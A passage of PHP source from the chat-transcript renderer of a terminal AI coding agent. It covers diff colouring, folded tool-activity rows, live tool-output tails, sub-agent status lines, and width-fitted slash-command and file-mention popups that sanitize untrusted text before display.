    /** The label an error-flagged row (Message::$error) opens with (ISS-097). */
    private const ERROR_ROW_LABEL = 'tui.chat.error_label';

    /** The recall hint closed under every error row (ISS-097). */
    private const ERROR_RETRY_HINT = 'tui.chat.error_retry_hint';

    /**
     * The style of a UI-only system row - a queued or refused prompt, a
     * launch, runtime or background notice, a compaction report (audit 15b-03,
     * decision N1).
     *
     * Notices stay INLINE, where they happened, even between a prompt and its
     * answer: moving them would make the transcript lie about the order of
     * events. What N1 changes is how they read. A system row the model DOES
     * see (the 70% reminder, a hook's additional context) and a notice the
     * model never sees used to render identically, as `system: …` in the dim
     * colour, so nothing told the user which of the two lines in the middle of
     * an exchange were part of the conversation. A notice now keeps the dim
     * colour and adds italics and its own `notice: ` label.
     *
     * Italic rather than SGR 2 (faint) for the reason {@see dim()} gives: faint
     * darkens the projected colour under {@see Theme::CONTRAST_MIN}, and a
     * notice is text the user has to read ("Queued (1 waiting)").
     */
    private static function notice(Theme $theme): Style
    {
        return self::dim($theme)->italic();
    }

    /**
     * Pick the {@see Style} for one unified-diff line from its marker column.
     * The `---`/`+++` file headers are matched before the bare `-`/`+` markers
     * they start with, otherwise a diff's own header would render as a giant
     * removal followed by a giant addition.
     *
     * Whether a `--- `/`+++ ` row IS a header is not decidable from the row
     * alone — `--` opens a comment in SQL, Lua, Haskell and Ada, so a deleted
     * `-- users table` arrives here looking exactly like a file header — so the
     * verdict comes from {@see DiffGutter::fileHeaders()}, which walks the block
     * and already knows whether a hunk is open. It is a required argument, not a
     * defaulted one, so a future caller has to decide rather than silently get
     * the ambiguous reading back.
     *
     * Public as the ONE marker-column vocabulary: the review overlay's rows
     * in `Tui\Renderer::reviewDiffRow()` paint through here, and
     * `tests/Tui/ShellContrastTest` keeps this file inside its census. The
     * three tints ride the theme's own shell trio — a raw ANSI palette number
     * names an entry the theme cannot move, and the M11 review
     * measured ANSI16 #00CDE5/#00CD00/#CD0000 failing the shell's own
     * CONTRAST_MIN floor on lit-up terminals; `shellInfo`/`shellSuccess`/
     * `shellError` are projected against the observed background, so every
     * theme carries them above the line.
     */
    public static function styleDiffLine(string $line, Theme $theme, bool $isHeader): Style
    {
        if ($isHeader) {
            return Style::new()->foreground($theme->systemLabel)->bold();
        }
        if (str_starts_with($line, '@@')) {
            return Style::new()->foreground($theme->shellInfo);
        }
        if (str_starts_with($line, '+')) {
            return Style::new()->foreground($theme->shellSuccess);
        }
        if (str_starts_with($line, '-')) {
            return Style::new()->foreground($theme->shellError);
        }

        return self::dim($theme);
    }

    /** Tool names a group's summary lists before folding the rest into `+N`. */
    private const GROUP_TOOL_NAMES = 3;

    /** Widest one tool name may be inside a group's summary, in cells. */
    private const GROUP_TOOL_NAME_COLS = 20;

    /**
     * An activity run ({@see ActivityRuns}) as ONE row:
     * `▸ 💭 3 thoughts, 🔧 5 tool calls (Bash ×3, Read ×2), ✗ 1 error · click to expand`.
     *
     * It rides the thought row's laws: one line clipped to the pane, never
     * wrapped (its head is recorded so {@see fitToPane()} truncates rather
     * than wraps it), and a `toolcall:<group key>` click zone on the same
     * registry every other foldable row uses — so a click, `Ctrl+O` and the
     * row walk drive one expansion map. Tool names are model-chosen, so each
     * is scrubbed and folded to one line before it is counted onto the row.
     * Errors stay visible while folded: the count is on the row, and the row
     * wears the error color.
     */
    private static function renderActivityGroup(ActivityRun $run, bool $open, bool $ctrlO, Theme $theme, int $width, ?\SugarCraft\Code\Agents\Live\AgentLiveRegistry $agents, RenderFrame $frame): string
    {
        $parts = [];
        if ($run->thoughts > 0) {
            $parts[] = '💭 ' . Lang::t($run->thoughts === 1 ? 'tui.chat.group.thought_one' : 'tui.chat.group.thoughts', ['count' => $run->thoughts]);
        }
        if ($run->calls > 0) {
            $parts[] = '🔧 ' . Lang::t($run->calls === 1 ? 'tui.chat.group.call_one' : 'tui.chat.group.calls', ['count' => $run->calls])
                . self::groupToolNames($run->tools);
        }
        if ($run->errors > 0) {
            $parts[] = '✗ ' . Lang::t($run->errors === 1 ? 'tui.chat.group.error_one' : 'tui.chat.group.errors', ['count' => $run->errors]);
        }
        if ($run->stopped > 0) {
            $parts[] = '⊘ ' . Lang::t('tui.chat.group.not_run', ['count' => $run->stopped]);
        }

        $width = max(1, $width);
        $summary = self::clipWithEllipsis(
            ScreenReaderMode::glyph(($open ? '▾ ' : '▸ ') . implode(', ', $parts)),
            $width,
        );
        $focused = self::isFocusedToolRow($run->key, $frame);
        $style = $run->errors > 0 && !$focused
            ? Style::new()->foreground($theme->shellError)
            : self::toolRowStyle($theme, $focused);
        $head = $style->render($summary);
        $frame->recordToolRowHead($head);
        self::recordToolCallZone($run->key, $head, $frame);

        $clicks = Chat::mouseClicksEnabled();
        $tail = '';
        if ($run->running !== []) {
            $tail .= ' · ' . \SugarCraft\Code\Agents\Live\AgentLiveRegistry::spinnerGlyph($agents?->spinnerFrame() ?? 0)
                . ' ' . Lang::t('tui.chat.group.running', ['count' => \count($run->running)]);
        }
        $tail .= match (true) {
            $open  => $clicks ? ' · ' . Lang::t('tui.chat.click_collapse') : '',
            $ctrlO => ' · ' . Lang::t($clicks ? 'tui.chat.click_or_ctrl_o_expand' : 'tui.chat.ctrl_o_expand'),
            default => $clicks ? ' · ' . Lang::t('tui.chat.click_expand') : '',
        };
        $room = $width - Width::of($summary);
        // The tail is advice, the summary is the fact: the tail is clipped
        // (or dropped) first so the counts always survive a narrow pane.
        $tail = $room > 3 ? self::clipWithEllipsis($tail, $room) : '';

        return $head . ($tail === '' ? '' : self::dim($theme)->render($tail));
    }

    /**
     * ` (Bash ×3, Read ×2, Edit, +2)` for a group's settled calls: busiest
     * first (ties keep first-seen order), the top {@see GROUP_TOOL_NAMES},
     * then how many other names were folded. '' when no call has a name.
     *
     * @param array<string, int> $tools name => count, first-seen order
     */
    private static function groupToolNames(array $tools): string
    {
        $named = [];
        $order = 0;
        foreach ($tools as $name => $count) {
            $safe = Width::truncate(self::oneLine((string) $name), self::GROUP_TOOL_NAME_COLS);
            if ($safe !== '') {
                $named[] = [$safe, $count, $order++];
            }
        }
        if ($named === []) {
            return '';
        }
        usort($named, static fn (array $a, array $b): int => [$b[1], $a[2]] <=> [$a[1], $b[2]]);

        $shown = [];
        foreach (\array_slice($named, 0, self::GROUP_TOOL_NAMES) as [$name, $count]) {
            $shown[] = $count > 1 ? $name . ' ×' . $count : $name;
        }
        $more = \count($named) - self::GROUP_TOOL_NAMES;
        if ($more > 0) {
            $shown[] = Lang::t('tui.chat.group.more', ['count' => $more]);
        }

        return ' (' . implode(', ', $shown) . ')';
    }

    /**
     * A "tool X is running" placeholder (see {@see Message::toolRunning()}) -
     * shown the moment a tool call is dispatched, before it finishes, so a
     * slow command doesn't look like nothing is happening. Replaced in
     * history with {@see renderToolResults()}'s finished marker once the
     * real result arrives (see Chat's ToolResultsMsg handling).
     *
     * A Task call's row also carries one live line per delegated run under
     * it (roadmap P-B2, {@see \SugarCraft\Code\Tui\AgentActivityLine}) from $agents. A Task member
     * still waiting for a free delegation slot (step 0.16's cap) says so on
     * the row itself — `queued:`, not `running:` — because nothing is running
     * yet and a spinner would claim otherwise.
     *
     * @param int $width the pane's usable columns; the live lines are fitted to it
     */
    private static function renderPendingToolCall(Message $msg, Theme $theme, RenderFrame $frame, array $expanded = [], int $width = 0, ?\SugarCraft\Code\Agents\Live\AgentLiveRegistry $agents = null, ?ImageLayer $images = null, ?Mosaic $mosaic = null, int $imageRows = 0, bool $withThought = true): string
    {
        $runs = $agents === null ? [] : $agents->forCall((string) $msg->pendingToolCallId);
        $queued = $runs !== [] && array_filter($runs, static fn ($run): bool => !$run->isQueued()) === [];
        // ISS-103: the working row animates off the same registry frame the
        // activity lines use; no registry (a bare preview render) parks on
        // the first frame instead of a hardcoded glyph.
        $spinner = Style::new()->foreground($theme->assistantLabel)->render(
            $queued ? '◌' : \SugarCraft\Code\Agents\Live\AgentLiveRegistry::spinnerGlyph($agents?->spinnerFrame() ?? 0),
        );
        $running = $spinner . ' ' . self::toolRowStyle($theme, self::isFocusedToolRow((string) $msg->pendingToolCallId, $frame))
            ->render(Lang::t($queued ? 'tui.tool.queued' : 'tui.tool.running', ['call' => self::oneLine($msg->content)]));
        $running .= self::agentLines($runs, $theme, $width, $agents, $frame);
        $running .= self::previewLines((string) $msg->pendingToolCallId, $theme, $width, $images, $mosaic, $imageRows);
        $running .= self::tailLines((string) $msg->pendingToolCallId, $theme, $width);

        // A collapsed activity group already counts this call's thought in
        // its summary row, so only the call itself is painted below it.
        if (!$withThought || $msg->reasoning === null || trim($msg->reasoning) === '') {
            return $running;
        }

        // Same key the finished row will compute (thoughtKey() reads the
        // text only), so a thought opened while the call runs stays open.
        return self::renderThought($msg->reasoning, $theme, $expanded, self::messageThoughtKey($msg), $frame) . "\n\n" . $running;
    }

    /**
     * The live-render preview block under a running image call (W2.4): a dim
     * percent/eta caption plus the newest diffusion frame, painted inside the
     * PreviewPaint quarter-pane budget so a thumbnail never outshouts the
     * chat. '' - leaving the row byte-identical to a no-preview render - when
     * no slot exists, no display protocol resolved, or the frame cannot be
     * drawn. Blob frames ride the sanctioned ImageLayer path (marker block in
     * the frame, bytes out-of-band), exactly like {@see renderToolImage()}.
     */
    private static function previewLines(string $callId, Theme $theme, int $width, ?ImageLayer $images, ?Mosaic $mosaic, int $imageRows): string
    {
        if ($callId === '' || $images === null || $mosaic === null || $width <= 0) {
            return '';
        }

        $slot = PreviewSlots::peek($callId);
        if ($slot === null) {
            return '';
        }

        $block = '';
        $caption = self::previewCaption($slot['progress'], $slot['eta']);
        if ($caption !== '') {
            $block .= "\n" . self::dim($theme)->render(self::clipWithEllipsis($caption, $width));
        }

        if ($slot['frameB64'] !== null) {
            $painted = PreviewPaint::paint($slot['frameB64'], $mosaic, $width, $imageRows);
            if ($painted !== null) {
                $block .= "\n" . ($mosaic->isInline()
                    ? $painted['body']
                    : $images->place($painted['body'], $painted['cols'], $painted['rows']));
            }
        }

        return $block;
    }

    /**
     * "  42% · eta 8s" for whatever the server reported; '' when it reported
     * neither. Progress arrives 0..1 upstream (A1111 /progress), clamped here
     * against a co-tenant's out-of-range readout, never against the frame.
     */
    private static function previewCaption(?float $progress, ?float $eta): string
    {
        $parts = [];
        if ($progress !== null) {
            $parts[] = (string) max(0, min(100, (int) round($progress * 100))) . '%';
        }
        if ($eta !== null && $eta >= 0) {
            $parts[] = 'eta ' . (string) (int) round($eta) . 's';
        }

        return $parts === [] ? '' : '  ' . implode(' · ', $parts);
    }

    /**
     * Tail lines painted under a running tool row: the newest
     * {@see TAIL_LINES} lines of the shell output the live pump has fed into
     * {@see \SugarCraft\Code\Tui\ToolTailSlots}.
     *
     * Same contract as {@see previewLines()}: '' - leaving the row
     * byte-identical to a no-tail render - when no slot exists, and each line
     * runs the frame sanitizer (ANSI/C0/C1/DEL stripped, CR mapped to a break
     * so a progress-bar repaint can never overwrite a neighbouring pane,
     * invisible bidi marked, zone sentinels stripped) before it is dim-rendered
     * and cell-clipped through {@see clipWithEllipsis()} - one line per row,
     * the render invariant every other transcript row obeys. When the tail
     * holds more lines than the paint budget, a dim `… N earlier lines`
     * caption says so above the shown ones; the ring's byte cap is honest
     * bookkeeping the caption line count alone cannot express, so it is the
     * visible overflow, not the slot's `truncated` flag, that earns the row.
     */
    private static function tailLines(string $callId, Theme $theme, int $width): string
    {
        if ($callId === '' || $width <= 0) {
            return '';
        }

        $slot = \SugarCraft\Code\Tui\ToolTailSlots::peek($callId);
        if ($slot === null || $slot['tail'] === '') {
            return '';
        }

        $lines = explode("\n", self::untrusted($slot['tail']));
        // A frame that ends on a newline owns no blank row: the shell's next
        // write will fill that line, so painting it now would show a gap.
        while ($lines !== [] && trim($lines[count($lines) - 1]) === '') {
            array_pop($lines);
        }
        if ($lines === []) {
            return '';
        }

        $earlier = max(0, count($lines) - self::TAIL_LINES);
        if ($earlier > 0) {
            $lines = array_slice($lines, $earlier);
        }

        $block = '';
        if ($earlier > 0) {
            $block .= "\n" . self::dim($theme)->render(self::clipWithEllipsis(
                Lang::t('tui.tool.tail_more', ['count' => $earlier]),
                $width,
            ));
        }
        foreach ($lines as $line) {
            $block .= "\n" . self::dim($theme)->render(self::clipWithEllipsis('  ' . $line, $width));
        }

        return $block;
    }

    /**
     * Live-tail paint budget: how many newest tail lines the
     * running row shows before the earlier-lines caption appears.
     */
    private const TAIL_LINES = 6;

    /**
     * The live lines of the runs under one Task row (roadmap P-B2), each on
     * its own row after a newline, or '' when there are none to draw. Queued
     * placeholders draw none — their row already says "queued".
     *
     * @param list<\SugarCraft\Code\Agents\Live\AgentLiveState> $runs
     * @param float|null $elapsedSeconds the settled row's own duration, which
     *        outranks the frames' clock for a finished run
     * @param bool $settled the row is a settled result: a run under it that
     *        never reported its end (the turn was cancelled, or died) draws
     *        nothing, since a frozen spinner would claim it is still running
     */
    private static function agentLines(array $runs, Theme $theme, int $width, ?\SugarCraft\Code\Agents\Live\AgentLiveRegistry $agents, RenderFrame $frame, ?float $elapsedSeconds = null, bool $settled = false): string
    {
        if ($agents === null || $width <= 0) {
            return '';
        }

        $lines = '';
        $running = false;
        foreach ($runs as $run) {
            if ($run->isQueued() || ($settled && !$run->isFinished())) {
                continue;
            }
            $line = \SugarCraft\Code\Tui\AgentActivityLine::render(
                $run,
                $width,
                $theme,
                $agents->spinnerFrame(),
                $agents->now(),
                $run->isFinished() && count($runs) === 1 ? $elapsedSeconds : null,
            );
            // Roadmap P-C2: each line opens its run's Agent View on a click.
            self::recordAgentLineZone($run->id, $line, $frame);
            $lines .= "\n" . $line;
            $running = $running || !$run->isFinished();
        }

        // Appendix P §4.1's batch hint, once, under the LAST Task row of the
        // batch that still has a run going — the newest such call in the
        // registry's arrival order. Gone once the batch has finished.
        if ($running && !$settled && $runs !== [] && self::lastRunningCall($agents) === $runs[0]->parentCallId) {
            $hint = Chat::mouseClicksEnabled()
                ? Lang::t(self::AGENT_BATCH_HINT) . ' · ' . Lang::t(self::AGENT_BATCH_HINT_CLICK)
                : Lang::t(self::AGENT_BATCH_HINT);
            $lines .= "\n" . self::dim($theme)->render(Width::truncate('    ' . $hint, $width));
        }

        return $lines;
    }

    /**
     * Whether {@see agentLines()} in its settled form reads the registry's
     * clock for $runs: a finished run with a start but no finish time, timed
     * from the clock unless it is the row's only run and $elapsed (the row's
     * own duration) stands in. Unfinished runs are not drawn on a settled row,
     * and a finished run's glyph is not the spinner.
     *
     * @param list<\SugarCraft\Code\Agents\Live\AgentLiveState> $runs
     */
    private static function settledRunsReadTheClock(array $runs, ?float $elapsed): bool
    {
        foreach ($runs as $run) {
            if ($run->isFinished() && $run->finishedAt === null && $run->startedAt !== null
                && ($elapsed === null || \count($runs) !== 1)) {
                return true;
            }
        }

        return false;
    }

    /** Lang key of the batch hint under a running Task batch (Appendix P §4.1). */
    public const AGENT_BATCH_HINT = 'tui.agent.batch_hint';

    /**
     * Click-zone prefix of a Task row's live agent line (roadmap P-C2):
     * `agent-line:<runId>`. Not the strip's `agent:` — the strip lists the
     * same runs in the same frame, and two zones with one id make the scan
     * throw and cost the frame every zone.
     */
    public const AGENT_LINE_ZONE_PREFIX = 'agent-line:';

    /** Lang key of its second half, said (after ` · `) only while clicks are on. */
    public const AGENT_BATCH_HINT_CLICK = 'tui.agent.batch_hint_click';

    /**
     * The parent call id of the newest delegated run still going, or null.
     */
    private static function lastRunningCall(\SugarCraft\Code\Agents\Live\AgentLiveRegistry $agents): ?string
    {
        $last = null;
        foreach ($agents->all() as $state) {
            if (!$state->isFinished() && !$state->isQueued() && $state->parentCallId !== '') {
                $last = $state->parentCallId;
            }
        }

        return $last;
    }

    /**
     * Remember that the live line $line of run $runId should become an
     * `agent-line:<runId>` click zone. The id is the run's own
     * (`subagent_<pid>_<uniqid>`), never its agent-supplied name, and is
     * held to {@see Mark}'s charset like every zone id. Recorded on the
     * frame's `agentLineZones` registry — the {@see RenderFrame} tool-call
     * detour, for the same layout reason.
     */
    private static function recordAgentLineZone(string $runId, string $line, RenderFrame $frame): void
    {
        $zoneId = self::AGENT_LINE_ZONE_PREFIX . $runId;
        $label = trim(\SugarCraft\Core\Util\Ansi::strip($line));
        if ($label === '' || !Chat::mouseClicksEnabled()
            || preg_match(self::ZONE_ID_CHARSET, $runId) !== 1 || strlen($zoneId) > Mark::MAX_ID_BYTES) {
            return;
        }

        $frame->recordAgentLineZone(['id' => $runId, 'label' => $label]);
    }

    /**
     * Turn each line recorded by {@see recordAgentLineZone()} into its
     * `agent-line:` zone on the bordered shell, located by its plain text the way
     * {@see markToolCalls()} locates a tool row — in order, each shell row
     * claimed at most once, so two lines that read alike map to their own
     * rows. A run drawn under two rows (never, today) keeps its first: a
     * duplicate zone id would cost the whole frame its zones.
     */
    private static function markAgentLines(string $shell, RenderFrame $frame): string
    {
        $zones = $frame->agentLineZones();
        if ($zones === []) {
            return $shell;
        }

        $lines = explode("\n", $shell);
        $from = 0;
        $marked = [];
        foreach ($zones as $zone) {
            if (isset($marked[$zone['id']])) {
                continue;
            }
            for ($i = $from, $n = count($lines); $i < $n; $i++) {
                if (str_contains(\SugarCraft\Core\Util\Ansi::strip($lines[$i]), $zone['label'])) {
                    $lines[$i] = Mark::zone(self::AGENT_LINE_ZONE_PREFIX . $zone['id'], $lines[$i]);
                    $marked[$zone['id']] = true;
                    $from = $i + 1;

                    break;
                }
            }
        }

        return implode("\n", $lines);
    }

    /**
     * What an expanded tool row ran, painted between its head and its output.
     *
     * A call with a string `command` argument (the shell tools) leads with a
     * prompt line - `$ ls -la`, a multi-line script continued under it - since
     * the command IS the call. Every other argument follows as a faint
     * `key: value` line. `description` is left out: it is already the head's
     * suffix, and repeating it is noise.
     *
     * The command is shown whole, as far as {@see INVOCATION_COMMAND_MAX_LINES}.
     * Other values are clipped to {@see INVOCATION_VALUE_MAX_LINES} lines,
     * because they are where a whole file body travels (`Write`'s `content`,
     * `Edit`'s strings) and the diff below already shows that change.
     * `ApplyPatch`'s `patch` goes further (roadmap 3.I-3): once the call
     * landed, the result's per-file diff IS the patch, applied, so the patch
     * text is left out rather than shown twice; a refused patch keeps it,
     * since then it is the only record of what was asked.
     *
     * Model-authored, so every line is {@see untrusted()}-scrubbed and has its
     * tabs expanded before it reaches the frame.
     */
    private static function renderInvocation(ToolResult $result, Theme $theme): string
    {
        $args = $result->arguments;
        unset($args['description']);
        if ($result->name === \SugarCraft\Code\Tools\BuiltIn\ApplyPatch::NAME && $result->hasDiff()) {
            unset($args['patch']);
        }
        if ($args === []) {
            return '';
        }

        $faint = self::dim($theme);
        $out = [];

        $command = $args['command'] ?? null;
        if (is_string($command) && trim($command) !== '') {
            unset($args['command']);
            $prompt = Style::new()->foreground($theme->assistantLabel)->bold()->render('$');
            foreach (self::invocationValueLines($command, self::INVOCATION_COMMAND_MAX_LINES) as $i => $line) {
                $out[] = ($i === 0 ? $prompt . ' ' : '  ') . $line;
            }
        }

        foreach ($args as $key => $value) {
            $text = is_string($value) ? $value : (json_encode($value, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE) ?: '');
            foreach (self::invocationValueLines($text, self::INVOCATION_VALUE_MAX_LINES) as $i => $line) {
                $out[] = $faint->render(($i === 0 ? self::oneLine((string) $key) . ': ' : '  ') . $line);
            }
        }

        return implode("\n", $out);
    }

    /**
     * One argument value as scrubbed display lines, clipped to $maxLines with
     * a trailing `… N more lines` so the clip is never silent.
     *
     * @return list<string>
     */
    private static function invocationValueLines(string $value, int $maxLines): array
    {
        $text = str_replace("\t", '    ', self::untrusted(rtrim($value)));
        $lines = array_map('rtrim', preg_split('/\r\n|\r|\n/', $text) ?: ['']);
        $hidden = count($lines) - $maxLines;
        if ($hidden > 0) {
            $lines = array_slice($lines, 0, $maxLines);
            $lines[] = Lang::t($hidden === 1 ? 'tui.tool.more_line' : 'tui.tool.more_lines', ['count' => $hidden]);
        }

        return $lines;
    }

    /**
     * The "/" popup: {@see Chat::slashMenuMatches()}'s filtered command list,
     * with the highlighted row ({@see Chat::slashMenuIndex()}) marked with
     * "▸" and rendered brighter than the rest. Returns '' (nothing rendered)
     * once matches is empty - inputBuf isn't slash-prefixed, already
     * contains a space, or the typed prefix matches no command.
     *
     * Two things this surface used to lack that the Ctrl+P palette beside it
     * already had (Phase 4 item 5):
     *
     * - the ARGUMENT HINT. `CommandSpec::$argumentHint` was parsed from command
     *   frontmatter, set on the built-in rows that take arguments, and read by
     *   nothing - so "/rename" gave no clue that it wants a name.
     * - MATCHED-CHARACTER HIGHLIGHTING, through the SAME {@see Highlighter} and
     *   the same reopen-the-row-style dance {@see renderPalette()} performs -
     *   not a second implementation. What the popup needed was the indices,
     *   which {@see CommandRegistry::filter()} was throwing away;
     *   {@see Chat::slashMenuMatchResults()} is the seam that keeps them.
     *
     * WIDTH: the row is fitted to $budget as a WHOLE, in priority order -
     * description first, then hint, then (only for a name too wide for the
     * budget entirely) the name. A row wider than the frame is not a cosmetic
     * problem here: {@see render()} paints one logical line per physical row,
     * so an over-wide row collides with the one below it.
     *
     * Three different widths are involved and they are easy to confuse, so each
     * is named with the domain it is true of - all three measured with
     * `Width::string()` over `CommandRegistry::all()`, and all three
     * `/websearch`'s:
     *
     * - its HINT ALONE is 58 columns,
     * - its popup head `/name <hint>` is 69,
     * - its `  /name <hint>` column in the `/help` listing is 71
     *   (that one is {@see \SugarCraft\Code\Chat}'s domain, not this one).
     *
     * The hint is the first thing truncated after the description because the
     * name is the row's identity and the description is what the row is FOR; a
     * hint reduced to "<queâ¦" still says the command takes an argument, which
     * is the whole job of showing it.
     *
     * The description clip is newer than the hint fitting and it is a FIX, not
     * a refinement: until it landed nothing clipped the row, so the `/websearch`
     * row rendered 45 columns wide (`Width::string()` on the stripped row,
     * marker included) inside a 20-, 30- OR 40-column terminal - exactly the
     * overflow this comment used to claim was impossible. Pinned at seven widths
     * by `RendererTest::testSlashMenuFitsTheWholeRowNotJustTheHint()`.
     *
     * HEIGHT (ISS-046): {@see renderView()} hands this renderer the rows the
     * frame has left below the input box, so the popup can never grow the
     * block the tail clip slides over. When the match list is longer than
     * that, it is WINDOWED around {@see Chat::slashMenuIndex()} — the
     * highlighted row is always on screen — and the hidden rows are counted
     * by a faint "↑ N more" / "↓ N more" row at the respective edge, the
     * same convention the side panes use.
     */
    private static function renderSlashMenu(Chat $chat, Theme $theme, int $maxRows): string
    {
        $matches = $chat->slashMenuMatches();
        if ($matches === []) {
            return '';
        }

        $results = $chat->slashMenuMatchResults();
        $selected = $chat->slashMenuIndex();

        // The shell's own chrome, then this popup's border + padding(0, 1), then
        // the two columns every row spends on its "▸ "/"  " marker.
        //
        // The 12-cell floor only holds while the terminal can afford it: the
        // popup sits at column 0 below the input box, so its true ceiling is
        // the terminal minus its OWN chrome and the marker. Without that cap
        // the floor made the popup 18 cells wide on a 16-column terminal
        // (audit 15b-09). Never below 1: the name clip below takes
        // `$budget - 1`, and clipToWidth() is a codepoint cut, not a wrap.
        $budget = max(1, min(
            max(12, $chat->cols() - self::SHELL_CHROME_COLS - self::SLASH_MENU_CHROME_COLS - 2),
            $chat->cols() - self::SLASH_MENU_CHROME_COLS - 2,
        ));

        $highlighter = new Highlighter();
        // Underlined as well as recoloured, for the reason renderPalette() gives:
        // the selected row is already bold userLabel, so colour alone would make
        // its matched run indistinguishable from the rest of the row.
        $matchStyle = Style::new()->foreground($theme->userLabel)->bold()->underline();

        $lines = [];
        foreach ($matches as $index => $spec) {
            $rowStyle = $index === $selected
                ? Style::new()->foreground($theme->userLabel)->bold()
                : Style::new()->foreground($theme->systemLabel)->faint();

            // Sanitized BEFORE any width is measured, so every clip below
            // budgets the bytes that actually reach the terminal. CommandSpec::
            // fromFile() already cleans a command file's text at load; this
            // pass is defence in depth for every other way a spec is built
            // (CommandSpec::new(), the bare constructor), because the popup is
            // joined into the frame raw - an ESC/BEL/CR here goes straight to
            // the wire (audit 15b-16).
            $specName = self::slashMenuText($spec->name);
            $description = self::slashMenuText($spec->description);
            $argumentHint = $spec->argumentHint === null ? null : self::slashMenuText($spec->argumentHint);

            // ISS-036's display half, widened by INT-3: whose file this row
            // is AND whose format produced it, right behind the name — an
            // override the operator cannot SEE is the same silence the launch
            // report this badge ships beside fixes for the launch. Built-in
            // rows carry no tier and no source, so they carry no badge, and
            // the badges are never clipped: the description tail absorbs
            // their width through both budgets below (audit 15b-16
            // sanitization already covers the bytes — tier and source are
            // loader-set data, but the popup treats every piece of a row as
            // hostile input).
            $badges = array_filter([$spec->tierBadge(), $spec->sourceBadge()]);
            $badge = $badges === [] ? '' : ' ' . self::slashMenuText(implode(' ', $badges));

            // The name keeps its columns ahead of everything else, so this clip
            // only bites on a name wider than the whole budget - which the
            // max(12, …) floor above rules out for every built-in row (the
            // widest is `/websearch` at 10 columns with its slash, measured with
            // `Width::string()` over `CommandRegistry::all()`) on any terminal
            // of 18 columns or more, but not for a loaded custom command, whose
            // name comes from a filename, nor on a terminal narrower than that.
            // `$budget - 1` leaves the slash its cell. Floored at 0, not 1: at a
            // 1-cell budget a 1-cell name plus the slash would be one cell
            // wider than the popup was sized for.
            $plainName = self::clipToWidth($specName, max(0, $budget - 1));
            [$hint, $tail] = self::fitSlashMenuRow($plainName, $badge, $description, $argumentHint, $budget);
            // The shortcut column: the chord from the key table, pushed to the
            // popup's right edge when the row leaves two columns for the gap.
            $chord = KeyBindingRegistry::commandShortcut($spec->name);
            if ($chord !== null) {
                $used = Width::string('/' . $plainName . $badge . $hint . $tail);
                $gap = $budget - $used - Width::string($chord);
                if ($gap >= 2) {
                    $tail .= str_repeat(' ', $gap) . $chord;
                }
            }

            // Highlight the NAME only, and against the plain text: the styled
            // run carries SGR bytes that no width budget can measure, so every
            // clip above has to be decided before the highlighter runs.
            $reopen = self::sgrOpen($rowStyle);
            $match = $results[$index] ?? new MatchResult('', $spec->name, 0, []);
            if ($match->haystack !== $plainName) {
                // Re-key the match onto the name as CLIPPED. Highlighter drops
                // indices past the end of its haystack, so a matched run the
                // clip cut off simply stops being highlighted rather than
                // slicing the wrong bytes out of the shorter string.
                $match = new MatchResult($match->needle, $plainName, $match->score, $match->matchedIndices);
            }
            $name = $highlighter->highlight(
                $match,
                static fn(string $run): string => $matchStyle->render($run) . $reopen,
            );

            $lines[] = $rowStyle->render(($index === $selected ? '▸ ' : '  ') . '/' . $name . $badge . $hint . $tail);
        }

        // ISS-046: the window. When the list fits under $maxRows this paints
        // exactly the frame the popup always painted; otherwise the cap is
        // centered on the highlighted row and faint "more" rows count what
        // the cut left out on each side. Extracted verbatim as
        // {@see menuWindow()} for the TUI-1 mention popup, which shares the
        // whole contract — including the two "more" lang rows.
        $lines = self::menuWindow($lines, $selected, $maxRows, $theme, $budget);

        return Style::new()
            ->border(ScreenReaderMode::border(Border::normal()))
            ->borderForeground($theme->border)
            ->padding(0, 1)
            ->render(implode("\n", $lines));
    }

    /**
     * ISS-046's window contract, shared by both candidate popups (the "/"
     * menu and the TUI-1 `@` menu). When the list fits under $maxRows this
     * returns the lines untouched; otherwise the cap is centered on the
     * highlighted row and faint "more" rows count what the cut left out on
     * each side. A side touching an edge gives its reserved row back to the
     * items (so up to $maxRows-1 entries are visible with one marker), and
     * the extension always leaves at least one item beyond the surviving
     * marker — a "more" row that would say "1 more" about nothing is not
     * rendered at all.
     *
     * @param list<string> $lines pre-styled item rows, in list order
     *
     * @return list<string>
     */
    private static function menuWindow(array $lines, int $selected, int $maxRows, Theme $theme, int $budget): array
    {
        $total = count($lines);
        if ($total <= $maxRows) {
            return $lines;
        }

        $itemCap = max(1, $maxRows - 2);
        $start = max(0, min($selected - intdiv($itemCap, 2), $total - $itemCap));
        $end = $start + $itemCap;
        if ($start === 0) {
            $end = $end + 1 < $total ? $end + 1 : $total - 1;
        } elseif ($end === $total) {
            $start = $start - 1;
        }

        $window = array_slice($lines, $start, $end - $start);
        $moreStyle = Style::new()->foreground($theme->systemLabel)->faint();
        // The marker pays the SAME width budget an item row pays (marker
        // excluded, the box's longest row rules), or a 15-column
        // "↓ 46 more" would widen the box past a 7-column terminal —
        // FrameWidthClipTest sweeps exactly that.
        if ($start > 0) {
            array_unshift($window, $moreStyle->render('  ' . self::clipToWidth(Lang::t('tui.slash.more_above', ['count' => $start]), $budget)));
        }
        if ($end < $total) {
            $window[] = $moreStyle->render('  ' . self::clipToWidth(Lang::t('tui.slash.more_below', ['count' => $total - $end]), $budget));
        }

        return $window;
    }

    /**
     * TUI-1 (plan_comparison): the fuzzy `@` file popup. Same box, same
     * width budget, same windowing as {@see renderSlashMenu()} — one popup
     * is ever up, and they share the row budget in the frame — with the row
     * being a file instead of a command: the basename (or the whole path,
     * when only the path carried the match) with the matched codepoints
     * highlighted, then the directory it lives in, faint, absorbing whatever
     * columns the name leaves.
     */
    private static function renderMentionMenu(Chat $chat, Theme $theme, int $maxRows): string
    {
        if (!$chat->mentionPopupOpen()) {
            return '';
        }

        $rows = $chat->mentionPopupRows();
        $selected = $chat->mentionMenuIndex();

        // The identical budget derivation and its reasoning live above, in
        // renderSlashMenu(); the two popups sit in the same frame slot, so
        // they must be the same width or the frame keystone sweeps would
        // disagree with each other popup-to-popup.
        $budget = max(1, min(
            max(12, $chat->cols() - self::SHELL_CHROME_COLS - self::SLASH_MENU_CHROME_COLS - 2),
            $chat->cols() - self::SLASH_MENU_CHROME_COLS - 2,
        ));

        $highlighter = new Highlighter();
        $matchStyle = Style::new()->foreground($theme->userLabel)->bold()->underline();

        $lines = [];
        foreach ($rows as $index => $row) {
            $rowStyle = $index === $selected
                ? Style::new()->foreground($theme->userLabel)->bold()
                : Style::new()->foreground($theme->systemLabel)->faint();

            // Every piece is hostile filename data (a repo may contain a
            // file named with an ESC); sanitized before measured, exactly
